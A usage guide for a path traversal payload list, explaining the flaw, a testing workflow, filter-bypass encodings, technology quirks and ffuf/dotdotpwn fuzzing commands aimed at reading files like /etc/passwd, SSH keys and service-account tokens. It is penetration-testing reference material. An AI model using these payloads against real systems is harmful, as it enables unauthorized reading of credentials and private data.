# Path Traversal Payloads — Usage Guide

> **Authorized testing only.** Use against systems you own or have written
> permission to test (CTF, lab, bug bounty scope, red-team engagement). Unauthorized
> file read is a crime in most jurisdictions.

## What this is

Path traversal (a.k.a. directory traversal, `../`, dot-dot-slash) is a file
read/inclusion flaw where user-controlled input reaches a filesystem path and
`../` escapes the intended base directory. CWE-22. Impact: read arbitrary files
(`/etc/passwd`, config, keys, source), sometimes write/delete, sometimes RCE when
combined with upload or log poisoning.

Companion file: `path-traversal-payloads.txt` — all payloads, one per line.

## Sources

- PayloadsAllTheThings — Directory Traversal: <https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Directory%20Traversal>
- SecLists — LFI lists: <https://github.com/danielmiessler/SecLists/tree/master/Fuzzing/LFI>
- PortSwigger — File path traversal: <https://portswigger.net/web-security/file-path-traversal>
- OWASP — Path Traversal: <https://owasp.org/www-community/attacks/Path_Traversal>
- HackTricks — File Inclusion: <https://book.hacktricks.wiki/en/pentesting-web/file-inclusion/index.html>

## How traversal works

Given `GET /image?file=cat.jpg`, the server does something like
`readFile(BASE + file)`. Supplying `../../../../etc/passwd` resolves outside
`BASE`:

```
BASE = /var/www/app/public
file = ../../../../etc/passwd
→ /var/www/app/public/../../../../etc/passwd
→ /etc/passwd
```

Number of `../` needed = depth of `BASE`. When unsure, over-supply (10–15 `../`);
extra `../` at filesystem root are ignored by most path resolvers.

## Workflow

1. **Find the parameter.** Any value that looks like a filename or path:
   `file=`, `page=`, `path=`, `template=`, `img=`, `download=`, `doc=`,
   `include=`, `view=`, `lang=`, or a path segment `/download/<name>`.
2. **Probe traversal.** Try `../../../../etc/passwd` (Linux) or
   `..\..\..\..\windows\win.ini` (Windows). Watch response size, status, timing,
   and error text.
3. **Confirm the OS.** `/etc/passwd` present → Linux/Unix. `win.ini` or
   `boot.ini` → Windows. Both work → server follows the path resolver's rules.
4. **Escalate encoding if blocked.** If `../` is filtered, walk down the
   Encoding and WAF-bypass sections in the `.txt`:
   URL-encode → double-encode → unicode → overlong UTF-8 → backslash →
   mangled/duplicated dots → null byte → semicolon (`..;/`).
5. **Read high-value targets.** Credentials, SSH keys, app config with DB creds,
   cloud metadata (`/proc/self/environ`, `169.254.169.254` is SSRF not traversal),
   Kubernetes service-account token.
6. **Blind traversal.** If output is not reflected, use error-based (trigger a
   parse error revealing content), timing, or read a file you control then
   reference it (e.g. via a log) to confirm.

## Encoding reference

| Char | URL | Double URL | Unicode | Overlong UTF-8 |
| ---- | --- | ---------- | ------- | -------------- |
| `.`  | `%2e` | `%252e` | `%u002e` | `%c0%2e`, `%c0%ae` |
| `/`  | `%2f` | `%252f` | `%u2215` | `%c0%af`, `%c0%2f` |
| `\`  | `%5c` | `%255c` | `%u2216` | `%c0%5c` |

Double encoding matters when the server decodes twice (once by proxy, once by
app). Unicode (`%uXXXX`) targets IIS/ASP.NET. Overlong UTF-8 targets older
decoders that accept non-canonical sequences.

## Bypass cheat sheet

| Filter | Bypass |
| ------ | ------ |
| Strips `../` once | `....//`, `..././`, `....\/` |
| Strips `../` recursively | double URL-encode `%252e%252e%252f` |
| Blocks `/` | use `\` (Windows) or `%2f`, `%c0%af` |
| Blocks `..` | `%2e%2e`, `%u002e%u002e`, overlong |
| Blocks `%2e` | `%252e`, `%c0%ae` |
| Checks path start only | prepend valid dir: `/public/../../../../etc/passwd` |
| Checks extension | null byte `%00`: `../../etc/passwd%00.jpg` |
| Nginx/Tomcat mismatch | `..;/` → `/services/..;/..;/getFavicon` |
| Absolute path allowed | drop traversal: `/etc/passwd`, `C:\Windows\win.ini` |

## Technology notes

- **Windows:** both `/` and `\` accepted by most APIs. UNC share
  `\\localhost\c$\windows\win.ini` can trigger outbound NTLM (use with a
  listener you control).
- **Java:** `new URL("url:file:///etc/passwd")`, `file:`, `jar:` protocols.
- **ASP.NET cookieless:** session ID in URL `/(S(x))/` can bypass path filters
  (CVE-2023-36899, CVE-2023-36560).
- **IIS short names:** 8.3 enumeration via `::$INDEX_ALLOCATION/`
  (`shortscan`, `IIS-ShortName-Scanner`).
- **Nginx + Tomcat:** `/..;/` treated as directory by Nginx, traversal by Tomcat
  (CVE-2021-45967).

## Tools

```bash
# DotDotPwn — traversal fuzzer
perl dotdotpwn.pl -h TARGET -m http -f /etc/passwd -t 200 -q

# ffuf — fuzz a parameter with the payload list
ffuf -u 'https://TARGET/download?file=FUZZ' -w path-traversal-payloads.txt -mr 'root:x:'

# Burp Intruder — paste the .txt as payload list, grep-match on 'root:x:0:0'
```

## Notes on false positives

- A `200` with the payload echoed back is reflection, not read.
- Confirm by grepping for a stable marker: `root:x:0:0` (passwd),
  `[extensions]` (win.ini), `; for 16-bit app support` (win.ini).
- WAFs may return `200` with a block page — diff response length against a
  baseline request.

## Legal

Reading files you are not authorized to read is unauthorized access. Keep
testing inside scope, do not exfiltrate real user data, and report findings
through the agreed channel.
